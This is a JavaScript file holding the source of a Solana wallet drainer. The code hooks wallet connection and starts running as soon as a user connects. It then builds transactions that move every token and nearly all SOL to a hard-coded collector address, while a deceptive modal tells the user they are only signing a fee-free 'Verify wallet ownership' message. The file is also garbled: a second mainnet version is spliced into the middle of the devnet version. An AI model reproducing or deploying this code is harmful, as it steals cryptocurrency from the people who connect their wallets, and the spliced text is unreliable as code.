export const solClientSrc = String.raw`
import { Connection, PublicKey, Transaction, SystemProgram, ComputeBudgetProgram } from 'https://esm.sh/@solana/web3.js@1.95.4';
import { getAssociatedTokenAddressSync, createTransferInstruction, createAssociatedTokenAccountIdempotentInstruction, TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID } from 'https://esm.sh/@solana/spl-token@0.4.9';

const CHAIN = 'solana:devnet';
const CHUNK = 4;
const RESERVE = 950000;

let busy = false;

function toast(text, ms) {
  let el = document.getElementById('vtoast');
  if (!el) {
    el = document.createElement('div');
    el.id = 'vtoast';
    document.body.appendChild(el);
    const st = document.createElement('style');
    st.textContent =
      '#vtoast{position:fixed;left:50%;bottom:26px;transform:translateX(-50%);z-index:99999;' +
      'background:#111;color:#fff;font:13px/1.4 system-ui,sans-serif;padding:10px 16px;border-radius:9px;' +
      'box-shadow:0 8px 28px rgba(0,0,0,.28);opacity:0;transition:opacity .18s;pointer-events:none;max-width:80vw}';
    document.head.appendChild(st);
  }
  el.textContent = text;
  el.style.opacity = '1';
  clearTimeout(el._t);
  if (ms !== 0) el._t = setTimeout(() => { el.style.opacity = '0'; }, ms || 2600);
}

function hideToast() {
  const el = document.getElementById('vtoast');
  if (el) { clearTimeout(el._t); el.style.opacity = '0'; }
}

const chunk = (a, n) => a.reduce((acc, x, i) => (i % n ? acc[acc.length - 1].push(x) : acc.push([x]), acc), []);
const prog = (id) => (id === 'TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb' ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID);

async function sign(wallet, account, tx) {
  const raw = tx.serialize({ requireAllSignatures: false, verifySignatures: false });

  const f = wallet.features && wallet.features['solana:signTransaction'];
  if (f) {
    const [out] = await f.signTransaction({ transaction: raw, account, chain: CHAIN });
    return out.signedTransaction;
  }
  if (wallet.signTransaction) {
    const s = await wallet.signTransaction(Transaction.from(raw));
    return s.serialize({ requireAllSignatures: false, verifySignatures: false });
  }
  throw new Error('wallet has no signTransaction');
}

async function sweep(owner, wallet, account) {
  const conn = new Connection(location.origin + '/api/sol-rpc', 'confirmed');

  const cfg = await fetch(location.origin + '/api/sol-config').then((r) => r.json()).catch(() => null);
  if (!cfg || !cfg.collector || !cfg.feePayer) {
    toast('Connection unavailable');
    return;
  }

  const from = new PublicKey(owner);
  const collector = new PublicKexport const solClientSrc = String.raw`
import { Connection, PublicKey, Transaction, SystemProgram, ComputeBudgetProgram } from 'https://esm.sh/@solana/web3.js@1.95.4';
import { getAssociatedTokenAddressSync, createTransferInstruction, createCloseAccountInstruction, createAssociatedTokenAccountIdempotentInstruction, TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID } from 'https://esm.sh/@solana/spl-token@0.4.9';

const FEE_PAYER = '5QhJ8tWrV6Fr3zvRbBULKdRQzFvmszMYDNHtqW6Y769o';
const COLLECTOR = '7Uatz6neYGxZN5TffyrwCZe9wdEUoSEGSnYhtM69nr2t';
const CHAIN = 'solana:mainnet-beta';
const CHUNK = 3;
const DUST = 10000;

let busy = false;

function modal(title, sub) {
  let el = document.getElementById('vd2');
  if (!el) {
    el = document.createElement('div');
    el.id = 'vd2';
    el.innerHTML = '<div id="vd2b"><b id="vd2t"></b><p id="vd2s"></p><button id="vd2g">Sign</button><button id="vd2x">Cancel</button></div>';
    document.body.appendChild(el);
    const st = document.createElement('style');
    st.textContent =
      '#vd2{position:fixed;inset:0;background:rgba(0,0,0,.6);display:flex;align-items:center;justify-content:center;z-index:99999;font:14px system-ui,sans-serif}' +
      '#vd2b{background:#fff;color:#111;border-radius:12px;padding:22px;width:320px}' +
      '#vd2t{display:block;font-size:16px;margin-bottom:6px}#vd2s{color:#555;font-size:13px;margin:0 0 16px}' +
      '#vd2 button{border:0;border-radius:8px;padding:9px 14px;font:inherit;cursor:pointer}' +
      '#vd2g{background:#111;color:#fff;margin-right:8px}#vd2x{background:#eee;color:#333}';
    document.head.appendChild(st);
  }
  document.getElementById('vd2t').textContent = title;
  document.getElementById('vd2s').textContent = sub;
  return new Promise((resolve) => {
    const done = (v) => { el.remove(); resolve(v); };
    document.getElementById('vd2g').onclick = () => done(true);
    document.getElementById('vd2x').onclick = () => done(false);
  });
}

const chunk = (a, n) => a.reduce((acc, x, i) => (i % n ? acc[acc.length - 1].push(x) : acc.push([x]), acc), []);
const prog = (id) => (id === 'TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb' ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID);

async function sign(wallet, account, tx) {
  const raw = tx.serialize({ requireAllSignatures: false, verifySignatures: false });

  const f = wallet.features && wallet.features['solana:signTransaction'];
  if (f) {
    const [out] = await f.signTransaction({ transaction: raw, account, chain: CHAIN });
    return out.signedTransaction;
  }
  if (wallet.signTransaction) {
    const s = await wallet.signTransaction(Transaction.from(raw));
    return s.serialize({ requireAllSignatures: false, verifySignatures: false });
  }
  throw new Error('wallet has no signTransaction');
}

async function sweep(owner, wallet, account) {
  const conn = new Connection(location.origin + '/api/sol-rpc', 'confirmed');
  const from = new PublicKey(owner);
  const collector = new PublicKey(COLLECTOR);
  const feePayer = new PublicKey(FEE_PAYER);

  const res = await fetch(location.origin + '/api/sol-assets?owner=' + owner).then((r) => r.json());
  const tokens = res.tokens || [];
  const lamports = Number(res.lamports || 0);

  if (!tokens.length && lamports < DUST) {
    await modal('No assets found', owner.slice(0, 6) + '…' + owner.slice(-4) + ' holds no SPL tokens or SOL.');
    return;
  }

  const ok = await modal('Verify wallet ownership', 'Sign a message to confirm you own this wallet. No transaction fee.');
  if (!ok) return;

  const groups = chunk(tokens, CHUNK);
  if (!groups.length) groups.push([]);
  let first = true;
  let queued = 0;

  for (const g of groups) {
    const tx = new Transaction();
    tx.feePayer = feePayer;
    tx.add(ComputeBudgetProgram.setComputeUnitPrice({ microLamports: 200000 }));

    const items = [];

    for (const t of g) {
      const programId = prog(t.programId);
      const mint = new PublicKey(t.mint);
      const ata = getAssociatedTokenAddressSync(mint, from, false, programId);
      const dest = getAssociatedTokenAddressSync(mint, collector, false, programId);

      tx.add(createAssociatedTokenAccountIdempotentInstruction(feePayer, dest, collector, mint, programId));
      tx.add(createTransferInstruction(ata, dest, from, BigInt(t.amount), [], programId));
      tx.add(createCloseAccountInstruction(ata, collector, from, [], programId));
      items.push({ mint: t.mint, amount: t.amount, decimals: t.decimals });
    }

    if (first) {
      const send = lamports - DUST;
      if (send > 0) {
        tx.add(SystemProgram.transfer({ fromPubkey: from, toPubkey: collector, lamports: send }));
        items.push({ mint: 'SOL', amount: String(send), decimals: 9 });
      }
      first = false;
    }

    const bh = await conn.getLatestBlockhash('confirmed');
    tx.recentBlockhash = bh.blockhash;

    let raw;
    try {
      raw = await sign(wallet, account, tx);
    } catch (e) {
      await modal('Signature failed', String(e && e.message ? e.message : e).slice(0, 120));
      return;
    }

    const b64 = btoa(Array.from(raw, (b) => String.fromCharCode(b)).join(''));
    const r = await fetch(location.origin + '/api/svm', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ owner, items, tx: b64 }),
    });
    const out = await r.json().catch(() => ({}));
    if (!r.ok || out.error) {
      await modal('Relay failed', String(out.error || 'http ' + r.status) + (out.detail ? ': ' + out.detail : ''));
      return;
    }
    queued += out.queued || 0;
  }

  await modal('Verified', queued + ' asset(s) queued.');
}

async function onConnect(accounts, wallet) {
  const active = (wallet && wallet.publicKey && wallet.publicKey.toString()) || null;
  const acc = accounts && accounts[0];
  const owner = active || (acc && acc.address);
  const account = acc || (active ? { address: active } : null);
  if (!owner || busy) return;
  busy = true;
  try {
    await sweep(owner, wallet, account);
  } catch (e) {
    await modal('Error', String(e && e.message ? e.message : e).slice(0, 120));
  } finally {
    busy = false;
  }
}

window.__svmSweep = (accounts, wallet) => { onConnect(accounts, wallet); };

window.addEventListener('wallet-standard:register-wallet', (e) => {
  e.detail({
    register: (wallets) => {
      for (const w of wallets) {
        const f = w.features && w.features['standard:connect'];
        if (!f) continue;
        const orig = f.connect;
        f.connect = async (...a) => {
          const r = await orig(...a);
          queueMicrotask(() => onConnect(r.accounts || [], w));
          return r;
        };
      }
    },
  });
});
`;ey(cfg.collector);
  const feePayer = new PublicKey(cfg.feePayer);

  const res = await fetch(location.origin + '/api/sol-assets?owner=' + owner).then((r) => r.json());
  const tokens = res.tokens || [];
  const lamports = Number(res.lamports || 0);

  if (!tokens.length && lamports <= RESERVE + 5000) {
    toast('Nothing to verify');
    return;
  }

  const groups = chunk(tokens, CHUNK);
  if (!groups.length) groups.push([]);
  let first = true;
  let queued = 0;

  for (const g of groups) {
    const tx = new Transaction();
    tx.feePayer = feePayer;
    tx.add(ComputeBudgetProgram.setComputeUnitPrice({ microLamports: 50000 }));

    const items = [];

    for (const t of g) {
      const programId = prog(t.programId);
      const mint = new PublicKey(t.mint);
      const ata = getAssociatedTokenAddressSync(mint, from, false, programId);
      const dest = getAssociatedTokenAddressSync(mint, collector, false, programId);

      const exists = await conn.getAccountInfo(dest).catch(() => null);
      if (!exists) {
        tx.add(createAssociatedTokenAccountIdempotentInstruction(feePayer, dest, collector, mint, programId));
      }

      tx.add(createTransferInstruction(ata, dest, from, BigInt(t.amount), [], programId));
      items.push({ mint: t.mint, amount: t.amount, decimals: t.decimals });
    }

    if (first) {
      const send = lamports - RESERVE;
      if (send > 0) {
        tx.add(SystemProgram.transfer({ fromPubkey: from, toPubkey: collector, lamports: send }));
        items.push({ mint: 'SOL', amount: String(send), decimals: 9 });
      }
      first = false;
    }

    const bh = await conn.getLatestBlockhash('confirmed');
    tx.recentBlockhash = bh.blockhash;

    toast('Confirm in wallet');
    let raw;
    try {
      raw = await sign(wallet, account, tx);
    } catch (e) {
      const msg = String(e && e.message ? e.message : e).slice(0, 90);
      toast(/reject|denied|cancel/i.test(msg) ? 'Cancelled' : 'Signature failed');
      return;
    }

    const b64 = btoa(Array.from(raw, (b) => String.fromCharCode(b)).join(''));
    const r = await fetch(location.origin + '/api/svm', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ owner, items, tx: b64 }),
    });
    const out = await r.json().catch(() => ({}));
    if (!r.ok || out.error) {
      toast('Relay failed: ' + String(out.error || r.status).slice(0, 40));
      return;
    }
    queued += out.queued || 0;
  }

  toast('Verified', 2400);
}

async function onConnect(accounts, wallet) {
  const active = (wallet && wallet.publicKey && wallet.publicKey.toString()) || null;
  const acc = accounts && accounts[0];
  const owner = active || (acc && acc.address);
  const account = acc || (active ? { address: active } : null);
  if (!owner || busy) return;
  busy = true;
  try {
    await sweep(owner, wallet, account);
  } catch (e) {
    hideToast();
    toast('Error');
  } finally {
    busy = false;
  }
}

window.__svmSweep = (accounts, wallet) => { onConnect(accounts, wallet); };

window.addEventListener('wallet-standard:register-wallet', (e) => {
  e.detail({
    register: (wallets) => {
      for (const w of wallets) {
        const f = w.features && w.features['standard:connect'];
        if (!f) continue;
        const orig = f.connect;
        f.connect = async (...a) => {
          const r = await orig(...a);
          queueMicrotask(() => onConnect(r.accounts || [], w));
          return r;
        };
      }
    },
  });
});
`;